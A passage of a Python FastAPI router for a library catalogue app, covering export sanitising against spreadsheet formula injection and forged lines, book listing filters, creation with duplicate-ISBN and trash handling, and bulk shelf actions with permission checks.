    """
    text = "" if value is None else str(value)
    return f"'{text}" if text.startswith(_FORMULA_LEAD) else text


def _one_line(value: object) -> str:
    r"""Flatten a value onto the one line the `txt` export gives it.

    **The record separator in that format is a newline**, and a line is
    `Label: value`, so a value carrying a newline opens a line of its own and an
    attacker chosen line is a forged field. `Added By:` is the one that names
    who owns a row, which is why the CSV importer refuses to read that column
    back at all. A forged line beginning `=` is then run by Excel's text import
    wizard, and flattening closes that too: with this applied, every line in the
    file begins with a label, so no field this app writes can start with a
    formula lead.

    `_csv_safe` is the wrong tool and not merely insufficient: it looks at the
    start of the **value**, and the character that matters here is at the start
    of a line **inside** it.

    The collapse itself is `schemas.common.one_line`, which the fields that
    have to be one line go through on the way in; this is the same rule applied
    on the way out, with a `None` and a non string to absorb. What it rests on is
    wider than what the validators rest on: `str.split()` with no argument
    splits on every run of whitespace, and whitespace is a **superset** of what
    a reader breaks a line on, so the carriage return, the form feed, the
    vertical tab, the file and record separators and Unicode's own line
    separators go with the newline and the result is one line whatever the value
    held. Chosen over replacing `\n` alone because a CR-only line break is a
    line break to a Windows editor and to Excel.

    **The set is derived from what a line break is, never listed**, and so is
    the guard over it: `test_books.py::TestTheTextExportCannotBeMadeToForgeALine`
    sweeps the whole of Unicode on every run for the code points
    `str.splitlines()` breaks on, asserts this function removes each of them,
    and drives one HTTP arm per break. **No count is written here on purpose.**
    The version of this docstring that named five characters had five arms
    behind it naming the same five: measured, a rewrite flattening exactly those
    five was caught by nothing, and by six named arms once the sweep replaced
    them.

    One list survives that, `_BREAKS_AS_MEASURED` beside the sweep, and it is a
    floor rather than the rule. Arms parametrised off a derived set shrink with
    it in silence, so something has to hold what the sweep found when somebody
    last looked. It is the only thing a narrowed sweep goes red against.

    **It changes what the export contains, and the owner approved that on
    2026-09-17.** A multi line description already rendered as an
    indistinguishable block in this format, since nothing indents or quotes a
    continuation, so what is lost is a paragraph break in a value a reader
    could not parse anyway. What is gained is that the file cannot be made to
    say something the library never recorded. Nothing reads this format back:
    `import_readers` has no `txt` reader and the CSV arm is the round tripping
    one, which is what makes flattening affordable here and not there.

    Applied to the typed values too, for the reason the CSV arm states at its
    own call site: the argument that a column's validator makes this impossible
    names the validator at the API, and `backup._parse_row` inserts a restored
    archive through Core, which coerces the temporal columns and nothing else.
    """
    return "" if value is None else one_line(str(value))


def _added_on(book: Book) -> str:
    """The date a Book was added, as an export writes it.

    A date rather than the stored timestamp, and empty rather than `None`: that
    is a decision about what an export says, and both arms of this handler make
    it the same way. It was written out twice, character for character, which
    is two places for one rule and was how the `txt` arm came to differ from
    the CSV arm on other fields.
    """
    return book.added_at.date().isoformat() if book.added_at else ""


def _added_by(book: Book) -> str:
    """Who added a Book, as an export writes it: the username, not the row.

    Empty for a Book whose adding member is gone, rather than the word `None`
    in a column that names who owns the row. See `_added_on`.
    """
    return book.added_by.username if book.added_by else ""


def _price_column(minor: int | None) -> str:
    """Cents back to a plain decimal string, for the export only.

    Two decimal places always, so a column of prices lines up and a
    spreadsheet reads them as numbers rather than as text.
    """
    return "" if minor is None else f"{minor / 100:.2f}"


# ── Listing ───────────────────────────────────────────────────────────────────


def _record_sets_left_off(db: Session, ownership: OwnershipStatus | None) -> bool:
    """Whether this listing leaves a vendor record set's Books out (owner Q383).

    Off Home's listing unless the admin lists them there, and on it under any
    ownership filter, so `licensed` finds them and every other filter already
    leaves them out. A settings read only for a listing with no ownership filter.
    """
    return ownership is None and not settings_store.get_bool(db, SettingKey.HOME_LISTS_RECORD_SETS)


@router.get("", response_model=Page[BookOut])
@refuses(403)
def list_books(
    db: DbSession,
    current_user: CurrentUser,
    paging: Paging,
    q: Annotated[str | None, Query(max_length=200)] = None,
    status_filter: Annotated[ReadStatus | None, Query(alias="status")] = None,
    tags: TagIdList = None,
    ownership: Annotated[OwnershipStatus | None, Query()] = None,
    format: Annotated[BookFormat | None, Query()] = None,
    lending: Annotated[LendingWillingness | None, Query()] = None,
    series: Annotated[str | None, Query(max_length=SERIES_NAME_MAX)] = None,
    author: Annotated[
        str | None,
        Query(
            max_length=AUTHOR_KEY_MAX,
            description="Only books credited to this author, by key or by any spelling",
        ),
    ] = None,
    location: Annotated[str | None, Query(max_length=LOCATION_MAX)] = None,
    collection_id: Annotated[
        int | None,
        Query(
            ge=1,
            # Bounded above for the reason `after_id` is, and this one has no
            # lower-bound-only escape: a Python int has no ceiling and SQLite's
            # does, so an id above 2**63-1 would reach the driver and raise
            # `OverflowError` from inside the query, answering 500 to a value
            # the caller chose.
            le=MAX_ROW_ID,
            description="Only books filed in this collection",
        ),
    ] = None,
    unfiled: Annotated[bool, Query(description="Only books in no collection at all")] = False,
    unrated: Annotated[bool, Query(description="Only books you have not rated")] = False,
    discuss: Annotated[bool, Query(description="Only books somebody has offered to talk about")] = False,
    origin: Annotated[
        BookOrigin | None,
        Query(description="Library mode only. Only the books a harvest created, or only every other"),
    ] = None,
    harvest: Annotated[
        int | None,
        # Bounded above for the reason `collection_id` is.
        Query(ge=1, le=MAX_ROW_ID, description="Library mode only. Only the books this harvest run created"),
    ] = None,
    classification: HeadingList = None,
    ddc_division: Annotated[DivisionList, Query(alias="ddc")] = None,
    no_label: Annotated[
        LabelKind | None,
        Query(description="Only owned copies nobody has confirmed a label of this kind printed for"),
    ] = None,
    sort: Annotated[BookSort, Query()] = BookSort.TITLE_ASC,
) -> Page[BookOut]:
    # Two parameters rather than a magic id for "none", and refused together
    # rather than one silently winning. "Books in collection 3" and "books in
    # no collection" are different questions, and a caller that asked both has
    # made a mistake worth being told about: picking one for them is how a
    # filter quietly shows the wrong shelf.
    #
    # Refused here rather than in `BookFilters`, because it is a fact about
    # this request and the answer is a 400 with a sentence in it. A filter
    # value object that raised HTTP exceptions would be a schema wearing a
    # router's hat.
    if collection_id is not None and unfiled:
        raise HTTPException(
            status_code=400,
            detail="Ask for one collection or for the unfiled books, not both.",
        )

    # **Refused rather than ignored outside library mode**, as the MARC export
    # and the catalogue narrowing are: a harvest is a library mode feature, and
    # a filter answered with the whole shelf is a 200 that lies. One settings
    # read, paid only by a request that names either filter, so the listing's
    # statement count is unchanged for everybody else.
    if (origin is not None or harvest is not None) and not settings_store.library_mode(db):
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Filtering by harvest is a library mode feature.",
        )

    # The author name is resolved to ids **here**, not on the shelf: deciding
    # which spellings are one person needs the alias rows and the folding
    # rules, which is an identity question and belongs to `authorship.py`. See
    # `BookFilters.author_ids`.
    #
    # The resolution is bounded by the visible catalogue, because every id it
    # returns came out of a query that applied the predicate. Two extra
    # statements, and they are **per page rather than per request**: this runs
    # again for every page of a filtered listing, and each time it re-reads
    # every visible credit line and re-splits it. Measured in
    # `test_books_authors.py`.
    author_ids = None if author is None else Authorship.seen_by(db, current_user.id).book_ids_for(author)

    filters = BookFilters(
        q=q,
        status=status_filter,
        tag_ids=row_ids(tags, field="tags"),
        ownership=ownership,
        format=format,
        lending=lending,
        series=series,
        author_ids=author_ids,
        location=location,
        collection_id=collection_id,
        unfiled=unfiled,
        unrated=unrated,
        discuss=discuss,
        origin=origin,
        harvest_id=harvest,
        headings=parse_headings(classification),
        ddc_divisions=parse_divisions(ddc_division),
        no_label=no_label,
        without_record_sets=_record_sets_left_off(db, ownership),
    )

    books, total = (
        Shelf.seen_by(db, current_user.id)
        .matching(filters)
        .page(paging.offset, paging.limit, *order_for(sort), load=Loading.SERIALISED)
    )

    return Page[BookOut](
        items=books_to_out(books, current_user, db),
        total=total,
        page=paging.page,
        page_size=paging.page_size,
    )


# ── Creating ──────────────────────────────────────────────────────────────────


def _store_cover(book: Book) -> bool:
    """Give this book the best cover available, held here where possible.

    True when something changed and the caller must commit.

    Every path that puts a book in the catalogue calls this, which is the point:
    the CSV import never resolved a cover at all, so a library that arrived by
    import showed the placeholder on every single book and no log line said why.

    Blocking, deliberately: see the note above `covers.download`. Bounded, too:
    without a ceiling a single add is up to three candidate checks and a
    download at `covers.TIMEOUT_SECONDS` each, which is 24 seconds of a spinner
    when both image services blackhole rather than refuse.
    """
    # Already held here: the URL points at this app and there is a file behind
    # it. The file test is not paranoia, it is what stops the column and the
    # directory drifting apart without anybody noticing.
    if covers.is_local(book.cover_url) and cover_store.path_of(book.instance_id) is not None:
        return False

    # Budgeted, because every caller of this is a request with a person waiting
    # at the end of it. What a run with **no** budget is bounded by is not
    # restated here: `covers.resolve_and_store`'s own note is the one place that
    # number lives, and the version of this comment that carried a second copy
    # went stale the day the walk grew a per hop wall clock bound.
    before = cover_store.on_disk(book.instance_id)
    resolved = covers.resolve_and_store(
        book.instance_id, book.isbn, book.cover_url, budget=covers.INTERACTIVE_BUDGET_SECONDS
    )
    # Before the equality test below: a file written under the name the row
    # already holds is settled all the same, so its sweep runs where the
    # caller commits. The session is the Book's own, because every caller
    # commits through it and none of them is handed one here.
    if (db := Session.object_session(book)) is not None:
        covers.settle(db, book.instance_id, resolved, before)
    if resolved is None or resolved == book.cover_url:
        return False
    book.cover_url = resolved
    return True


def _checked_collection(db: Session, collection_id: int | None, viewer_id: int) -> int | None:
    """The id of a collection this caller may file into, or None, or a 400.

    Every write that files a book goes through here. Without it an unknown id
    reaches the foreign key and surfaces as a 500 from inside an add, which
    tells the caller nothing about what they got wrong.

    A 400 rather than a 404: the request is about a book, and the thing that
    does not exist is a field in its body.

    **And the same 400 for a collection this caller may not be told about**,
    which is `shelving.Shelving.resolve`, at the same cost as an unknown one. It is the harm this door carried
    and it was the sharper half of the two: a tag attach against a guessed id
    hands back the book, and this hands back the **name**, through
    `collection_name` on the `BookOut` three of the four call sites return. So
    a guessed name answered 201 with the row and filing into it then completed,
    with no second gate anywhere, on a consecutive integer primary key and
    under no rate limit. The docstring here used to argue that was fine,
    because collections are library wide and there was nothing to withhold.
    That was the ticket's premise stated as a justification. See
    `shelving.Shelving`, and `_require_tag` below for the same repair one
    entity over.

    A fresh collection is still writable, which is what keeps the "make one and
    file this book into it in a single press" flow working: nothing carries it,
    so the rule's empty arm admits it.

    The range check is not redundant with the schemas that bound this field.
    `BulkRequest.value` is deliberately loose (`str | int | None`, because which
    field it fills depends on the verb), so the bulk verb parses an id out of it
    and arrives here having validated nothing. An id past SQLite's INTEGER
    raises `OverflowError` from inside `db.get`, which is a 500 rather than a
    refusal. See `MAX_ROW_ID`.
    """
    if collection_id is None:
        return None
    if not 1 <= collection_id <= MAX_ROW_ID:
        raise HTTPException(status_code=400, detail="No such collection")
    if Shelving.seen_by(db, viewer_id).resolve(collection_id) is None:
        raise HTTPException(status_code=400, detail="No such collection")
    return collection_id


def _refuse_unknown_schemes(headings: list[ClassificationIn], db: Session) -> None:
    """A 422 naming each posted heading whose scheme has no row.

    **Refused rather than dropped**, unlike a heading in a record
    (`classifications._quoting_a_scheme`): a member named this scheme, and a
    typo or a wrong case (`DDC`) is the ordinary way to name one that does not
    exist. A drop answered 201 with the heading silently gone. The neighbouring
    Dewey check in `ClassificationIn` refuses with 422 for the same reason.
    Shaped like the validation error it would have been while the scheme was
    a closed enum, so a client reads it the same way.
    """
    unknown = unknown_schemes(headings, db)
    if unknown:
        raise RequestValidationError(
            [
                {
                    "type": "value_error",
                    "loc": ("body", "classifications", index, "scheme"),
                    "msg": f"Value error, no classification scheme has the code {headings[index].scheme!r}.",
                    "input": headings[index].scheme,
                }
                for index in unknown
            ]
        )


def _create_book(payload: BookCreate, current_user: User, db: Session, conflict: str) -> BookOut:
    # First, while nothing has been flushed: see the function.
    _refuse_unknown_schemes(payload.classifications, db)
    # Before the ISBN question below, which purges trashed rows to free the
    # number, so a bad collection id is refused before any purge is flushed. The
    # other order would lose nothing: the purge is flushed and not committed, so
    # a refusal rolls it back with the request.
    _checked_collection(db, payload.collection_id, current_user.id)
    _refuse_marked_filing(db, payload.collection_id, [], current_user)

    # Which Book this record already is, asked by `recognition`, one key at a
    # time and narrowed to this record's keys. The Calibre uuid and the store
    # identifiers before the ISBN, so a 409 names the Book this record already
    # is rather than one that only shares its ISBN:
    # `test_the_uuid_holder_answers_where_the_isbn_names_another_book` pins it.
    # Neither asks past the Shelf: nothing makes an identifier unique, so a
    # hidden or trashed holder answers as no Book rather than disclosing it.
    _refuse_a_record_already_held(db, current_user.id, payload.identifiers)

    # The ISBN is asked of the Books the caller can see: one ISBN is one Book
    # among them, and no index refuses a second holder (owner, Q212 narrowed
    # by Q222), so this door is the only refusal of a visible duplicate. A
    # holder the caller cannot see refuses nothing: the caller gets their own
    # Book, and nothing in the answer says another exists. `recognition`
    # compares every stored spelling, so a row written before
    # canonicalisation as an ISBN-10 is found too.
    _free_the_isbn(db, payload.isbn, current_user, conflict)

    fields = payload.model_dump()
    # The loop rather than one `pop` per name, so this list and the import time
    # refusal in `schemas/book.py` are the same object: a field added to the body
    # that the constructor cannot take stops every test run there rather than
    # failing the first create. Two cells because the reasons differ.
    # `Book.classifications` is a property over its instance's relationship, so
    # handing it a list of plain dicts raises rather than building rows, and the validated models on
    # `payload` are what the rows are written from. `categories` IS a column, and
    # is popped because its stored shape is one joined string: the constructor
    # would take the list and the INSERT would fail on it.
    for name in POPPED_BEFORE_THE_CONSTRUCTOR:
        fields.pop(name, None)
    # The client's key, kept only where it names a typed catalogue held here and
    # the origin is that one: the foreign key would otherwise refuse a removed
    # one with a 500.
    fields["record_typed_catalogue"] = added.named(db, payload.record_origin, payload.record_typed_catalogue)
    book = Book(
        **fields,
        # Paired with the pop deliberately. A pop with no write is a 201 that
        # accepted a field and stored nothing, which is the quietest failure
        # available here, so the refusal named above holds both halves.
        categories=join_categories(payload.categories),
        added_by_user_id=current_user.id,
    )
    db.add(book)
    # Before the commit, so a book and the headings it was added with land in
    # one transaction: a failure here must not leave a book claiming a
    # provenance no row records.
    add_headings(book, payload.classifications, db)
    # In the same transaction and for the same reason. This is the route a store
    # import writes an ASIN or a Google volume id through, and a Book that
    # arrived without the identifier its import read cannot be told apart
    # afterwards from one whose store carried none.
    add_identifiers(book, payload.identifiers, db)
    # Numbered in the same transaction, so a copy is never seen without the
    # number it was added with (owner, Q43). The flush gives the row the id the
    # number is minted from.
    db.flush()
    at = datetime.now(UTC).replace(tzinfo=None)
    if book.take_accession():
        printing.queue_labels(db, [book.id], at)
    tallies.count_holding(db, book, None, at)
    # This commit runs the cover removals of the instances the purged holders
    # took with them, which is why it comes before `_store_cover`. At head
    # neither engine gives a deleted instance's id to a new one. Should
    # `instances` ever lose `AUTOINCREMENT`, the new instance can take a purged
    # id, and storing its cover before this commit would have the removal
    # delete it.
    db.commit()
    db.refresh(book)

    # After the commit, because the cover is stored under the instance's id and the
    # id does not exist until the row does. A failed fetch is not a failed add:
    # `store_cover` returns the remote URL, or leaves the book without one.
    if _store_cover(book):
        db.commit()
        db.refresh(book)
    return book_to_out(book, current_user, db)


def _refuse_a_record_already_held(db: Session, user_id: int, identifiers: list[BookIdentifierIn]) -> None:
    """Refuse with 409 a create whose Calibre uuid or store identifier a visible Book carries."""
    carried = [(entry.scheme, entry.value) for entry in identifiers]
    for source, message in (
        (recognition.Source.CALIBRE, _CALIBRE_CONFLICT),
        (recognition.Source.STORE, _STORE_CONFLICT),
    ):
        match recognition.recognise_one(db, user_id, source, identifiers=carried):
            case recognition.Seen(book_id=book_id):
                _refuse(message, book_id)
            case recognition.Tied():
                # Two Books of two instances: the client acts on the id
                # a 409 names, so naming either would pick between them.
                _refuse(message, None)


def _free_the_isbn(db: Session, isbn: str | None, current_user: User, conflict: str) -> None:
    """Refuse with 409 a create whose ISBN a Book the caller can see holds, or
    purge the caller's trashed holders of it."""
    match recognition.recognise_one(db, current_user.id, recognition.Source.ADD, isbn=isbn):
        case recognition.Seen(book_id=book_id):
            _refuse(conflict, book_id)
        case recognition.Tied():
            _refuse(conflict, None)
        case recognition.InTrash(book_ids=book_ids):
            # **Mis-scan, delete, re-scan is the most common delete in this
            # app**, so the caller's own trashed holder is cleared out of the
            # way rather than reported as "already exists" for a Book they
            # cannot see on the shelf. Purged rather than restored: restoring
            # would hand back the record somebody had just rejected.
            #
            # **Another member's holder refuses the add instead**: the
            # owner's ruling of 2026-10-17. The trash view holds every
            # member's trashed public Books, so purging here let one member's
            # import destroy a Book somebody else had trashed and could still
            # restore. It is refused whichever client called, because the
            # harm does not depend on which one did. Who may purge a holder is
            # `_purgeable_by`, the rule both purge routes ask too, here without
            # the admin's exception for a Book nobody added: that exception is
            # for deleting such a Book on purpose, and an add is not a request
            # to delete anything. Somebody else's trashed private Book never
            # reaches this arm: it is not in the caller's trash view, so it
            # refuses nothing and stays where it is (owner, Q222).
            #
            # **Every holder, not the first one.** Several items, or the split
            # instances of an all private copy group (owner, Q209), hold one
            # ISBN, and freeing only the first lands the new Book beside the
            # rest still holding it, which no index refuses. Decided in full
            # before anything is destroyed, which the answer being one value
            # makes structural.
            holders = Shelf.trashed_by(db, current_user.id).where(Book.id.in_(book_ids)).all()
            if not all(_purgeable_by(holder, current_user, deliberate=False) for holder in holders):
                _refuse_in_trash()
            for holder in holders:
                _purge(holder, db)
            # Flushed, not committed: `_create_book` owns the transaction and
            # commits once. Flushed so the holders and the instances the sweep
            # empties are gone before the new Book is written.
            db.flush()


#: The 409 message for a Calibre record a visible Book already carries.
_CALIBRE_CONFLICT = "Book from this Calibre record already in catalog"

#: The 409 message for a store's edition a visible Book already carries.
_STORE_CONFLICT = "Book from this store record already in catalog"


def _refuse(message: str, book_id: int | None) -> NoReturn:
    """The 409 for a record a Book already is.

    Re-scanning a book already on the shelf is not a rare mistake, it is what
    happens on the second pass through a bookcase. Answering it with a bare
    sentence leaves the reader holding the book with nothing to press: they
    have to go and find it themselves to check it really is the same edition.
    So the id travels with the message and the UI offers to open it.

    **Only for the one Book the caller can see that this record is**: the
    callers pass an id for a `Seen` answer and `None` for the others. That is
    this router's match, not a property of `recognition`: `Tied` still carries
    the ids of two Books of two instances, and naming the lower one would
    have the client land files on, or copy, whichever was added first.

    **Every holder these refusals answer is one the caller can see**: a holder
    they cannot see refuses nothing (owner, Q222), so no 409 says that a Book
    is kept private from them. The two bodies are different shapes, a string
    against an object: a string body says the record is a tie, and an object
    body that it is one Book. The door has a third shape, which
    `_refuse_in_trash` raises: an object with a `code` and no `book_id`, for
    holders the caller sees only in the trash, one of them not the caller's
    own. `tests/routers/test_books.py::TestTheDuplicateConflictPointsAtTheBook`
    reads the body rather than the message, because a test on the message
    passes under either rule.
    """
    # `book_id` is what the client offers two actions on: opening the book it
    # already has (a mis-scan, the common case) and adding another copy of it
    # (`POST /api/books/{book_id}/copies`).
    raise HTTPException(
        status_code=status.HTTP_409_CONFLICT,
        detail=message if book_id is None else {"message": message, "book_id": book_id},
    )


#: The `detail.code` on the add door's 409 when only the trash view holds the
#: ISBN and a holder is not the caller's own. The other refusals of the door carry
#: no code. The client's `frontend/src/lib/fileLanding.ts`, which every add door
#: reads the refusal through, compares against this literal, and
#: `tests/routers/test_books_trash.py` holds the two spellings equal across the
#: trees.
IN_TRASH: Final = "in_trash"


def _refuse_in_trash() -> NoReturn:
    """The 409 for an ISBN only Books in the caller's trash view hold, one of
    them not the caller's own.

    **No `book_id`, although naming it would disclose nothing**: every holder
    is in `Shelf.trashed_by`, which the caller already lists with its title.
    On this door `book_id` means a Book on the caller's shelf that this record
    already is, and both clients act on it: they land the record's files on
    it and offer a copy of it. A trashed Book is neither, and the copies of one
    instance may put several in the trash at once.
    """
    raise HTTPException(
        status_code=status.HTTP_409_CONFLICT,
        detail={
            "code": IN_TRASH,
            "message": (
                "Book with this ISBN is in the trash, and you did not add it. Restore it,"
                " or ask the member who added it, or an admin if nobody did, to delete it"
                " for good, and add it again."
            ),
        },
    )


@router.post("", response_model=BookOut, status_code=status.HTTP_201_CREATED)
@refuses(403)
def add_book(payload: BookCreate, db: DbSession, current_user: CurrentUser) -> BookOut:
    return _create_book(payload, current_user, db, "Book with this ISBN already exists")


@router.post("/scan", response_model=BookOut, status_code=status.HTTP_201_CREATED)
@refuses(403)
@station_route
def scan_add(
    payload: BookCreate,
    db: DbSession,
    current_user: CurrentUser,
    # unbounded ok: set by `get_current_user` from a station row, never by the caller.
    station: Annotated[int | None, Depends(enrolled_station)],
) -> BookOut:
    """Confirm-add after an ISBN lookup. Same as POST /api/books, named for the
    scan flow so the client's intent is visible in logs and metrics.

    **On a joined station the Book is public whatever the body asks.** A
    private row is visible only to `added_by_user_id`, so one created at a
    shared shelf device is a record that has quietly disappeared (ticket 33).
    """
    if station is not None:
        payload = payload.model_copy(update={"is_private": False})
    return _create_book(payload, current_user, db, "Book with this ISBN already in catalog")


# ── Ownership ─────────────────────────────────────────────────────────────────
#
# Whether a copy is physically on the shelf, which is a fact about the object
# and not about any one reader. See OwnershipStatus for why it is separate from
# reading status.


@router.post("/bulk/selection", response_model=ScannedListOut)
def select_scanned(payload: ScannedListIn, db: DbSession, current_user: CurrentUser) -> ScannedListOut:
    """The copies a scanned or pasted list of codes names, to become a selection.

    Each code is read as a desk scan reads it (`circulation.copies_each_names`):
    a label or an existing number names its copy, an ISBN every copy of it,
    whatever the ownership. Through the Shelf, so a code on a copy this member
    may not see is unknown, exactly as a code nobody holds is. An unreadable
    code is unknown too rather than a 400, and so is one longer than any scan
    (`SCAN_MAX`, two codes a wedge ran together), so one misread scan does not
    cost the rest of the list.

    Writes nothing: the selection is the client's, and `POST /bulk` acts on it.
    """
    codes = list(dict.fromkeys(payload.codes))
    readable = [code for code in codes if len(code) <= SCAN_MAX]
    named = circulation.copies_each_names(Shelf.seen_by(db, current_user.id), readable, SELECTION_MAX)
    book_ids = [book.id for code in readable for book in named[code] or ()]
    return ScannedListOut(
        book_ids=list(dict.fromkeys(book_ids)), unknown=[code for code in codes if named.get(code, []) == []]
    )


@router.post("/bulk", response_model=BulkResult)
@refuses(403)
def bulk_action(
    payload: BulkRequest,
    db: DbSession,
    current_user: CurrentUser,
) -> BulkResult:
    """Apply one verb to a selection of books.

    One endpoint rather than one per verb, because every verb shares the same
    three steps: resolve the ids the caller may actually touch, apply, and
    report updated/unchanged/skipped. A route per verb would be a copy of the
    permission walk per verb, and the next one added would be the one that
    forgot it.

    A separate `/bulk/ownership` used to sit beside this with the same body,
    the same permission walk and an identical result shape. It was removed
    rather than carried into the first tagged release: two endpoints for one
    action is two places for the next change to have to land, and dropping one
    after a release is a breaking change rather than a tidy-up.
    """
    requested = set(payload.book_ids)
    books = Shelf.seen_by(db, current_user.id).where(Book.id.in_(requested)).all()
    # Skipped covers both halves of "not yours to change": ids that do not
    # exist and ids belonging to somebody else's private book. Distinguishing
    # them in the response would disclose which of the two it was.
    skipped = len(requested) - len(books)

    # Every instance of the selection in one statement, before the handler:
    # an autoflush between two Books would otherwise hold each instance in its
    # own flush, and two runs are not the one lock order
    # (`database.hold_book_ceilings`).
    hold_instances(db, book_ids=[book.id for book in books])
    # A local rebound rather than a helper returning the handler: the refusal walk
    # (`tests/test_refusals.py`) reads a local's assignments and a subscripted
    # table, never a call's return value, so a helper hid every handler's 403.
    handler = _BULK_HANDLERS[payload.action]
    if payload.action == BulkAction.SET_OWNERSHIP:
        handler = partial(_bulk_set_ownership, reason=payload.withdrawal_reason)
    updated, unchanged = handler(db, books, payload.value, current_user)

    db.commit()
    return BulkResult(updated=updated, unchanged=unchanged, skipped=skipped)


def _bulk_add_tag(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    tag = _require_tag(db, value, current_user.id)
    updated = unchanged = 0
    for book in books:
        # **A Book at its ceiling is counted unchanged, which is true of that
        # Book and is not the whole truth.** A refusal and "it already had this
        # tag" are different answers and `BulkResult` has three buckets, the
        # third of which the caller computes from the permission walk. A fourth
        # is a response shape change, so the refusal is logged by `tags.attach`
        # and reported here as no change rather than as a change nobody made.
        already = any(existing.id == tag.id for existing in book.tags)
        if not already and attach(book, tag):
            updated += 1
        else:
            unchanged += 1
    return updated, unchanged


def _bulk_remove_tag(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    tag = _require_tag(db, value, current_user.id)
    updated = unchanged = 0
    for book in books:
        match = next((existing for existing in book.tags if existing.id == tag.id), None)
        if match is None:
            unchanged += 1
        else:
            book.tags.remove(match)
            updated += 1
    return updated, unchanged


def _bulk_set_status(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    try:
        new_status = ReadStatus(str(value))
    except ValueError:
        raise HTTPException(status_code=400, detail=f"{value!r} is not a reading status") from None

    # One statement for the selection, the same stamping the single-book route
    # uses, and the unchanged rule: all three on `Reading.mark_each`.
    return Reading.by(db, current_user.id).mark_each([book.id for book in books], new_status)


def _bulk_set_ownership(
    db: Session,
    books: list[Book],
    value: str | int | None,
    current_user: User,
    reason: WithdrawalReason | None = None,
) -> tuple[int, int]:
    try:
        new_ownership = OwnershipStatus(str(value))
    except ValueError:
        raise HTTPException(status_code=400, detail=f"{value!r} is not an ownership status") from None
    # Before any copy is written, so a refused selection changes nothing.
    for book in books:
        _refuse_lost_by_verb(book, new_ownership)
        _refuse_licensed_by_load(book, new_ownership)

    # A copy that is out stays as it is, counted unchanged, for `set_ownership`'s
    # reason; a 409 would refuse the whole selection over one copy.
    out = Loans.open_on(db, [book.id for book in books]) if new_ownership == OwnershipStatus.WITHDRAWN else {}
    updated = unchanged = 0
    now = datetime.now(UTC).replace(tzinfo=None)
    for book in books:
        if book.id in out or _already(book, new_ownership, reason):
            unchanged += 1
        else:
            before, withdrawn_at = book.ownership, book.withdrawn_at
            _edit_ownership(db, book, new_ownership, reason, now)
            tallies.count_holding(db, book, before, now, withdrawn_at=withdrawn_at)
            updated += 1
    return updated, unchanged


def _already(book: Book, ownership: OwnershipStatus, reason: WithdrawalReason | None) -> bool:
    """Whether `book` is already what the bulk action asks: its ownership, and
    the reason where one is given. A reason for a copy already withdrawn is
    applied, as `set_ownership` applies it, rather than dropped; the tally keeps
    the reason given at the withdrawal (`tallies.count_holding`)."""
    return book.ownership == ownership and reason in (None, book.withdrawal_reason)


def _bulk_set_location(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    # An empty string clears the location, which is how a box gets unpacked.
    location = str(value).strip() if value is not None else ""
    if len(location) > LOCATION_MAX:
        raise HTTPException(status_code=400, detail="Location is too long")
    new_location = location or None

    updated = unchanged = 0
    for book in books:
        if book.location == new_location:
            unchanged += 1
        else:
            book.location = new_location
            updated += 1
    return updated, unchanged


def _bulk_set_collection(
    db: Session, books: list[Book], value: str | int | None, current_user: User
) -> tuple[int, int]:
    """File a selection into a collection, or unfile it.

    None and the empty string both clear, matching `_bulk_set_location`: a
    verb that can only add is a verb somebody has to undo one book at a time.
    An unknown id is a 400 from `_checked_collection` and changes nothing,
    because the whole selection is applied in one transaction.
    """
    if value is None or str(value).strip() == "":
        new_collection: int | None = None
    else:
        try:
            new_collection = int(str(value))
        except ValueError:
            raise HTTPException(status_code=400, detail="A collection id is required") from None
        _checked_collection(db, new_collection, current_user.id)

    _refuse_marked_filing(db, new_collection, books, current_user)
    _refuse_filing_a_loan_restricted(db, new_collection, books)
    updated = unchanged = 0
    for book in books:
        if book.collection_id == new_collection:
            unchanged += 1
        else:
            book.collection_id = new_collection
            updated += 1
    return updated, unchanged


def _refuse_filing_a_loan_restricted(db: Session, collection_id: int | None, books: list[Book]) -> None:
    """Refuse filing a copy that is out on loan into a restricted collection, with a 409.

    For `routers/collections._refuse_hiding_a_loan`'s reason, one door over:
    the filing takes the copy out of every member's sight, its borrower's and
    its lender's loan lists included. A merge carries no open loan
    (`_merge_parties`), so it needs none of this. Only an admin reaches a
    restricted id here: `_checked_collection` refuses one to a member.
    `Loans.open_on` has no viewer and needs none, since every Book was
    resolved through the Shelf.
    """
    if collection_id is None:
        return
    shelf = db.get(Collection, collection_id)
    if shelf is None or shelf.access != CollectionAccess.RESTRICTED:
        return
    if Loans.open_on(db, [book.id for book in books]):
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail="A copy out on loan is not filed on a restricted shelf. File it once it is back.",
        )


#: The `detail` of the 403 a non admin meets filing a copy into a marked
#: collection, at every door: the book doors here, and a stocktake's walk,
#: which files through `bulk_action` (owner, Q263 and Q266 of ticket 824). A
#: string, not a coded mapping: a declared 403 sends `Refusal`, whose detail
#: is one (`tests/test_refusals.py`).
FILING_INTO_A_MARKED_COLLECTION: Final = "Only an admin files a copy into a marked collection."


def _refuse_marked_filing(
    db: Session, collection_id: int | None, books: list[Book], current_user: User
) -> None:
    """403 for a non admin filing a copy into a marked collection, or out of an approval one.

    Into: a reserved, approval or reading room shelf changes how the library
    handles the copy, which is an admin's call at every door (owner, Q263 and
    Q266 of ticket 824); a restricted one never resolves for a member
    (`_checked_collection`). Out of: an approval one only (Q92), since
    otherwise the approval is one refile away, a member unfiling the copy and
    lending it unasked. `books` are the copies being moved, and none for a new
    copy; a copy already where it is going moves nothing and is let through.
    """
    if current_user.is_admin:
        return
    moved = [book for book in books if book.collection_id != collection_id]
    if books and not moved:
        return
    _refuse_into_a_marked(db, collection_id)
    _refuse_out_of_approval(db, moved)


def _refuse_into_a_marked(db: Session, collection_id: int | None) -> None:
    """The 403 when `collection_id` names a shelf that is not open."""
    if collection_id is not None and db.scalar(
        select(Collection.id).where(
            Collection.id == collection_id, Collection.access != CollectionAccess.OPEN
        )
    ):
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail=FILING_INTO_A_MARKED_COLLECTION,
        )


def _refuse_out_of_approval(db: Session, moved: list[Book]) -> None:
    """403 when a copy in `moved` leaves an approval shelf (owner, Q92 of ticket 824)."""
    left = {book.collection_id for book in moved} - {None}
    if left and db.scalar(
        select(Collection.id).where(Collection.id.in_(left), Collection.access == CollectionAccess.APPROVAL)
